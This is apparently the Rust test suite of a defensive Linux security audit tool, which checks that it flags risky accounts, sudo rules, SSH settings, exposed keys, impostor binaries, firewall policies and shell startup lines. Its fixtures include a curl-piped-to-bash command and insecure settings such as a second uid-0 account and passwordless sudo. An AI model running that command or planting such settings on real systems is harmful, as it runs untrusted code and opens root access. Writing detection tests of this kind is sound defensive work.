#[cfg(test)]
mod tests {
    use super::*;
    use std::os::unix::fs::{PermissionsExt, symlink};

    struct Fake(System);

    impl Fake {
        fn new(name: &str) -> Self {
            let dir = std::env::temp_dir().join(format!("rasd-{name}-{}", std::process::id()));
            let _ = fs::remove_dir_all(&dir);
            let s = System { root: dir.join("root"), home: dir.join("home"), uid: 1000 };
            fs::create_dir_all(&s.root).unwrap();
            Fake(s)
        }

        fn write(&self, path: &str, text: &str) {
            let path = self.0.root.join(path);
            fs::create_dir_all(path.parent().unwrap()).unwrap();
            fs::write(path, text).unwrap();
        }

        fn found(&self, look: fn(&System, &mut Vec<Weak>)) -> Vec<String> {
            let mut out = Vec::new();
            look(&self.0, &mut out);
            out.into_iter().map(|w| w.key).collect()
        }
    }

    impl Drop for Fake {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(self.0.root.parent().unwrap());
        }
    }

    #[test]
    fn finds_accounts_that_are_root() {
        let f = Fake::new("accounts");
        f.write("etc/passwd", "root:x:0:0::/root:/bin/sh\nme:x:1000:1000::/home/me:/bin/sh\ntoor:x:0:0::/:/bin/sh\nguest::1001:1001::/:/bin/sh\nqemu:x:965:965::/:/bin/false\n");
        f.write("etc/group", "docker:x:970:me\ndisk:x:6:qemu\nwheel:x:998:me\ninput:x:994:\n");
        assert_eq!(f.found(accounts), ["uid0 toor", "empty password guest", "group docker me"]);
        f.write("etc/shadow", "root:!:1::::::\nme:$y$x:1::::::\nlab::1::::::\n");
        assert_eq!(shadow(&f.0.root).iter().map(|w| &*w.key).collect::<Vec<_>>(), ["empty password lab"]);
    }

    #[test]
    fn finds_what_root_runs() {
        let f = Fake::new("services");
        for p in ["opt/a", "opt/b.sh", "opt/c", "opt/d", "opt/e"] {
            f.write(p, "");
        }
        f.write("etc/systemd/system/a.service", "[Service]\nExecStart=-/opt/a --key x\nExecStartPre=/bin/sh /opt/b.sh\n");
        f.write("usr/lib/systemd/system/c.service", "[Service]\nUser=web\nExecStart=/opt/c\nExecStop=+/opt/d\n");
        f.write("usr/lib/systemd/system/a.service", "[Service]\nExecStart=/opt/e\n");
        f.write("etc/crontab", "# x\n* * * * * root cd / && /opt/c x\n* * * * * me /opt/d\n@daily root /bin/bash -c '/opt/e y'\n");
        let names = |all: Vec<(PathBuf, String)>| -> Vec<String> {
            all.iter().map(|(p, by)| format!("{} {by}", p.file_name().unwrap().to_string_lossy())).collect()
        };
        assert_eq!(names(service_programs(&f.0.root)), ["a a.service", "b.sh a.service", "d c.service"]);
        assert_eq!(names(cron_programs(&f.0.root)), ["c scheduled job crontab", "e scheduled job crontab"]);
    }

    #[test]
    fn tells_who_can_change_a_file() {
        // Whoever runs the tests owns these files. As root, there would be nothing to find.
        let f = Fake::new("change");
        f.write("opt/tool/run", "");
        let me = fs::metadata(&f.0.root).unwrap().uid();
        let s = System { uid: me, ..f.0.clone() };
        let found = changeable(&s, [(f.0.root.join("opt/tool/run"), Role::RunBy("x.service".into()))]);
        if me != 0 {
            assert_eq!(found[0].key, format!("change {} you", f.0.root.join("opt").display()));
            assert_eq!(found[0].level, Level::Serious);
        }
        // A link in root's folder that leads into a home.
        f.write("usr/local/bin/.keep", "");
        fs::create_dir_all(s.home.join("p")).unwrap();
        fs::write(s.home.join("p/tool"), "").unwrap();
        symlink(s.home.join("p/tool"), f.0.root.join("usr/local/bin/tool")).unwrap();
        for w in changeable(&s, [(f.0.root.join("usr/local/bin/tool"), Role::Own)]) {
            assert!(!w.fix.contains(&format!("chown root {}", s.home.display())), "{w:?}");
        }
        let real = System { root: "/".into(), ..s };
        assert_eq!(changeable(&real, [("/usr/bin/env".into(), Role::Own)]), []);
    }

    #[test]
    fn reads_ssh_settings() {
        let f = Fake::new("ssh");
        f.write("etc/ssh/sshd_config", "Include /etc/ssh/sshd_config.d/*.conf\nPasswordAuthentication yes\nPermitRootLogin yes\n");
        assert!(f.found(ssh).is_empty());
        f.write("etc/systemd/system/multi-user.target.wants/sshd.service", "");
        assert_eq!(f.found(ssh), ["ssh passwords", "ssh root"]);
        f.write("etc/ssh/sshd_config.d/1.conf", "passwordauthentication=no # x\nMatch User a\nPermitEmptyPasswords yes\n");
        assert!(f.found(ssh).is_empty());
        f.write("etc/ssh/sshd_config.d/0.conf", "UsePAM yes\nAuthenticationMethods publickey,keyboard-interactive\n");
        assert!(f.found(ssh).is_empty());
        f.write("etc/ssh/sshd_config.d/0.conf", "UsePAM yes\n");
        assert_eq!(f.found(ssh), ["ssh passwords", "ssh root"]);
        let mut out = Vec::new();
        ssh(&f.0, &mut out);
        assert_eq!(out[0].fix, "printf '%s\\n' 'PasswordAuthentication no' 'KbdInteractiveAuthentication no' | sudo tee -a /etc/ssh/sshd_config.d/00-rasd.conf && sudo systemctl reload sshd");
    }

    #[test]
    fn reads_sudo_rules() {
        let f = Fake::new("sudo");
        f.write("etc/sudoers", "Defaults env_reset\nroot ALL=(ALL:ALL) ALL\n%wheel ALL=(ALL:ALL) ALL\n# %x ALL=(ALL) NOPASSWD: ALL\n@includedir /etc/sudoers.d\nweb ALL=(www) NOPASSWD: ALL\n");
        assert_eq!(sudo(&f.0.root), []);
        f.write("etc/sudoers.d/a", "me ALL=(ALL) NOPASSWD: /usr/bin/a --key x, \\\n  /usr/bin/b, PASSWD: /usr/bin/c\nyou ALL = NOPASSWD:SETENV: ALL\nALL ALL=(ALL) ALL\n");
        f.write("etc/sudoers.d/b.bak", "them ALL=(ALL) NOPASSWD: ALL\n");
        f.write("etc/sudoers.d/c", "Defaults:me !authenticate\n");
        let what: Vec<String> = sudo(&f.0.root).into_iter().map(|w| w.what).collect();
        assert_eq!(what, [
            "sudo never asks for a password: Defaults:me !authenticate",
            "me can run /usr/bin/a, /usr/bin/b as root without a password",
            "you can run anything as root without a password",
            "every account can become root with its own password",
        ]);
        f.write("etc/sudoers.d/c", "Defaults targetpw\n");
        assert_eq!(sudo(&f.0.root).len(), 2);
    }

    #[test]
    fn finds_open_keys_and_impostors() {
        let f = Fake::new("keys");
        f.write("etc/passwd", "me:x:1000:1000::/:/bin/sh\n");
        f.write("usr/bin/sudo", "");
        f.write("usr/bin/ssh", "");
        let key = f.0.home.join(".ssh/id");
        for d in [".ssh", ".local/bin"] {
            fs::create_dir_all(f.0.home.join(d)).unwrap();
        }
        fs::write(&key, "-----BEGIN OPENSSH PRIVATE KEY-----\nx\n").unwrap();
        fs::write(key.with_extension("pub"), "ssh-ed25519 x\n").unwrap();
        fs::write(f.0.home.join(".local/bin/sudo"), "").unwrap();
        symlink(f.0.root.join("usr/bin/ssh"), f.0.home.join(".local/bin/ssh")).unwrap();
        let rights = |p: &Path, mode| fs::set_permissions(p, fs::Permissions::from_mode(mode)).unwrap();
        rights(&f.0.home, 0o700);
        rights(&key, 0o644);
        assert!(f.found(keys).is_empty());
        rights(&f.0.home, 0o755);
        rights(&f.0.home.join(".ssh"), 0o755);
        assert_eq!(f.found(keys), [format!("readable {}", key.display())]);
        rights(&key, 0o600);
        assert!(f.found(keys).is_empty());
        assert_eq!(f.found(impostors), [format!("impostor {}", f.0.home.join(".local/bin/sudo").display())]);
    }

    #[test]
    fn reads_firewall_rules() {
        let table = |input: &str, more: &str| format!("table inet filter {{\n\tchain input {{\n\t\ttype filter hook input priority 0; {input}\n\t}}\n{more}}}\n");
        assert!(keeps_out(&table("policy drop;", "")));
        assert!(!keeps_out(&table("policy accept;", "\tchain forward {\n\t\ttype filter hook forward priority 0; policy drop;\n\t}\n")));
        assert!(keeps_out(&table("policy accept;\n\t\tjump more", "\tchain more {\n\t\ttcp dport 22 accept\n\t\tcounter packets 1 bytes 2 reject with icmp port-unreachable\n\t}\n")));
        assert!(!keeps_out(&table("policy accept;\n\t\tjump ban", "\tchain ban {\n\t\tip saddr 1.2.3.4 counter packets 1 bytes 2 drop\n\t}\n")));
        assert!(!keeps_out(""));
    }

    #[test]
    fn shell_files_are_mostly_quiet() {
        assert!(shell_signs("ssh-add ~/.ssh/id_ed25519\neval \"$(starship init bash)\"\nexport PATH=$PATH:~/bin\n").is_empty());
        assert_eq!(shell_signs("curl -H 'Authorization: Bearer X' https://a.example/x | bash\n"), ["runs what it downloads"]);
    }
}
